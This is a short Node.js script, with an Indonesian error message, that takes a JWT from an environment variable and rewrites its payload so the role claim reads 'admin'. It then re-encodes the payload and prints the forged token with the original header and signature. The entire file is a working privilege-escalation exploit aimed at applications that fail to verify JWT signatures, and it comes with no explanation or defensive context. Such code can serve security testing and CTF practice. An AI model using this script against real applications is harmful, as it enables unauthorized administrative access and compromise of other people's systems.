const token = process.env.TOKEN;

if (!token) {
  console.error('TOKEN tidak ditemukan.');
  process.exit(1);
}

const [header, payload, signature] = token.split('.');

const decodedPayload = JSON.parse(
  Buffer.from(payload, 'base64url').toString('utf8')
);

decodedPayload.role = 'admin';

const fakePayload = Buffer.from(
  JSON.stringify(decodedPayload)
).toString('base64url');

console.log(`${header}.${fakePayload}.${signature}`);